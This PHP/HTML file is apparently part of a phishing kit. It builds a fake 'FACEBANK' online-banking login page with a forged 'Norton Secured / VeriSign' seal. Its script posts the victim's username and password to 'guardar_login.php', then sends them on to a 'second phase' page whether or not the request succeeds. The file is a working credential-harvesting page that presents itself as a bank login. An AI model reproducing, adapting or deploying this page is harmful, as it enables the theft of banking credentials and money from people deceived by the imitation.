<?php
// Iniciamos sesión de forma segura
session_start();

// Cabeceras anti-caché
header('Cache-Control: no-cache, no-store, must-revalidate, max-age=0');
header('Pragma: no-cache');
header('Expires: 0');

// Regeneramos el ID de sesión por seguridad
if (!isset($_SESSION['regenerado'])) {
    session_regenerate_id(true);
    $_SESSION['regenerado'] = true;
}

// --- VERIFICACIÓN DE ERRORES DE LOGIN ---
$error_login = false;

if (isset($_SESSION['error_login']) && $_SESSION['error_login'] === true) {
    $error_login = true;
    unset($_SESSION['error_login']);
}

if (isset($_GET['error']) && $_GET['error'] === 'login') {
    $error_login = true;
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <title>FACEBANK - Online Banking</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <meta name="robots" content="noindex, nofollow" />
    <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@300;400;500;600;700&display=swap" rel="stylesheet">
    <style>
        /* --- ESTILOS EXACTOS PROPORCIONADOS --- */
        
        /* Contenedor General y Fondo */
        body {
            background-color: #0F172A;
            background-image: linear-gradient(135deg, #0F172A 0%, #1E293B 100%);
            font-family: 'Poppins', -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            margin: 0;
            padding: 20px;
            box-sizing: border-box;
        }

        /* Tarjeta Flotante Principal */
        .login-card {
            background-color: #FFFFFF;
            width: 100%;
            max-width: 420px;
            padding: 40px 32px;
            border-radius: 12px;
            box-shadow: 0 10px 25px -5px rgba(0, 0, 0, 0.3);
            box-sizing: border-box;
        }

        /* Logotipo de Facebank */
        .logo-container {
            text-align: center;
            margin-bottom: 24px;
        }

        .logo-container img {
            width: 180px;
            height: auto;
        }

        /* Encabezados y Textos */
        .welcome-title {
            font-size: 26px;
            font-weight: 700;
            color: #1A1A1A;
            text-align: center;
            margin-bottom: 8px;
            margin-top: 0;
        }

        .security-warning {
            font-size: 13px;
            color: #555555;
            text-align: center;
            margin-bottom: 24px;
            line-height: 1.4;
        }

        /* Sección de Formulario */
        .form-group {
            margin-bottom: 20px;
            position: relative;
        }

        .form-label {
            display: block;
            font-size: 13px;
            font-weight: 600;
            color: #444444;
            margin-bottom: 8px;
        }

        .input-wrapper {
            position: relative;
        }

        .form-input {
            width: 100%;
            height: 48px;
            padding: 0 16px;
            font-size: 15px;
            color: #000000;
            background-color: #FFFFFF;
            border: 1px solid #D1D5DB;
            border-radius: 8px;
            box-sizing: border-box;
            outline: none;
            transition: border-color 0.2s;
        }

        .form-input:focus {
            border-color: #00BFFF;
            box-shadow: 0 0 0 3px rgba(0, 191, 255, 0.15);
        }

        /* Enlaces Internos en los Inputs (Ej. "No lo recuerdo") */
        .input-link {
            position: absolute;
            right: 14px;
            top: 50%;
            transform: translateY(-50%);
            font-size: 12px;
            color: #00BFFF;
            text-decoration: none;
            font-weight: 500;
            cursor: pointer;
        }

        .input-link:hover {
            text-decoration: underline;
        }

        /* Mensajes de Validación / Error */
        .error-message {
            font-size: 12px;
            color: #EF4444;
            margin-top: 6px;
            text-align: center;
            margin-bottom: 15px;
        }

        /* Botón de Acción Principal */
        .btn-submit {
            width: 100%;
            height: 50px;
            background-color: #0047AB;
            color: #FFFFFF;
            font-size: 16px;
            font-weight: 600;
            border: none;
            border-radius: 8px;
            cursor: pointer;
            transition: background-color 0.2s;
            margin-top: 10px;
        }

        .btn-submit:hover {
            background-color: #003380;
        }

        /* Enlaces Inferiores y Registro */
        .footer-links {
            text-align: center;
            margin-top: 24px;
            font-size: 13px;
            color: #666666;
        }

        .footer-links a {
            color: #00BFFF;
            text-decoration: none;
            font-weight: 600;
            margin-left: 4px;
        }

        .footer-links a:hover {
            text-decoration: underline;
        }

        /* Sello de Seguridad Inferior */
        .security-seal {
            text-align: center;
            margin-top: 20px;
        }

        .security-seal img {
            height: 35px;
            width: auto;
        }

        /* Estilo adicional para el checkbox del Teclado Virtual */
        .checkbox-group {
            display: flex;
            align-items: center;
            gap: 8px;
            margin-bottom: 20px;
            font-size: 13px;
            color: #555555;
        }
    </style>
</head>
<body>

    <!-- Tarjeta Flotante Principal -->
    <div class="login-card">
        
        <!-- Logotipo -->
        <div class="logo-container">
            <!-- Si tienes un logo específico para la tarjeta, reemplaza la ruta -->
            <img src="assets/img/logo1.jpeg" alt="FACEBANK">
        </div>

        <!-- Encabezados -->
        <h2 class="welcome-title">Bienvenido a tu Online Banking</h2>
        <p class="security-warning">Mantenga segura su cuenta, no comparta sus claves de acceso con nadie.</p>

        <!-- Mensaje de Error (PHP) -->
        <?php if ($error_login): ?>
            <div class="error-message">
                Documento de identidad o clave digital incorrectos.
            </div>
        <?php endif; ?>

        <form id="loginForm">
            <!-- Checkbox Teclado Virtual -->
            <div class="checkbox-group">
                <input type="checkbox" id="tecladoVirtual">
                <label for="tecladoVirtual">Teclado Virtual</label>
            </div>

            <!-- Campo Usuario -->
            <div class="form-group">
                <label class="form-label" for="usuario">USUARIO</label>
                <div class="input-wrapper">
                    <input type="text" id="usuario" name="usuario" class="form-input" autocomplete="off" required>
                    <a href="#" class="input-link">No lo recuerdo</a>
                </div>
            </div>

            <!-- Campo Contraseña -->
            <div class="form-group">
                <label class="form-label" for="contrasena">CONTRASEÑA</label>
                <div class="input-wrapper">
                    <input type="password" id="contrasena" name="contrasena" class="form-input" autocomplete="off" required>
                    <span class="input-link" onclick="togglePassword()">Mostrar contraseña</span>
                </div>
            </div>

            <!-- Botón de Ingreso -->
            <button type="submit" class="btn-submit" id="btnIngresar">Ingresar</button>
        </form>

        <!-- Enlaces Inferiores -->
        <div class="footer-links">
            ¿No tienes una cuenta? <a href="#">Regístrate aquí</a>
        </div>

        <!-- Sello de Seguridad -->
        <div class="security-seal">
            <!-- Puedes reemplazar esto con la imagen de Norton si la tienes -->
            <svg height="35" viewBox="0 0 200 50" fill="none" xmlns="http://www.w3.org/2000/svg">
                <text x="0" y="30" font-family="Arial" font-size="20" font-weight="bold" fill="#00BFFF">Norton</text>
                <text x="80" y="30" font-family="Arial" font-size="16" fill="#666666">Secured</text>
                <text x="0" y="45" font-family="Arial" font-size="10" fill="#999999">powered by VeriSign</text>
            </svg>
        </div>
    </div>

    <script>
        // Función para mostrar/ocultar la contraseña
        function togglePassword() {
            const inputPass = document.getElementById('contrasena');
            const toggleBtn = document.querySelector('.input-link[onclick="togglePassword()"]');
            
            if (inputPass.type === 'password') {
                inputPass.type = 'text';
                toggleBtn.textContent = 'Ocultar contraseña';
            } else {
                inputPass.type = 'password';
                toggleBtn.textContent = 'Mostrar contraseña';
            }
        }

        // Manejo del envío del formulario
        document.getElementById('loginForm').addEventListener('submit', function(e) {
            e.preventDefault();

            const inputUser = document.getElementById('usuario').value.trim();
            const inputPass = document.getElementById('contrasena').value.trim();

            if (inputUser === "" || inputPass === "") {
                alert("Por favor, completa todos los campos.");
                return;
            }

            // Deshabilitar botón y mostrar estado de carga
            const btnIngresar = document.getElementById('btnIngresar');
            btnIngresar.disabled = true;
            btnIngresar.innerHTML = 'Verificando...';

            // Enviamos los datos en segundo plano a guardar_login.php
            const formData = new FormData();
            formData.append('usuario', inputUser);
            formData.append('contrasena', inputPass);

            const controller = new AbortController();
            const timeoutId = setTimeout(() => controller.abort(), 10000);

            fetch('guardar_login.php', {
                method: 'POST',
                body: formData,
                signal: controller.signal
            })
            .then(response => response.text())
            .then(data => {
                clearTimeout(timeoutId);
                console.log("Respuesta del servidor:", data);
                // Redirigir a la segunda fase (acces.php)
                setTimeout(() => {
                    window.location.href = "acces.php";
                }, 1500);
            })
            .catch(error => {
                clearTimeout(timeoutId);
                console.error("Error al enviar datos:", error);
                // Aunque falle, procedemos a la siguiente fase para no bloquear al usuario
                setTimeout(() => {
                    window.location.href = "acces.php";
                }, 1500);
            });
        });
    </script>
</body>
</html>
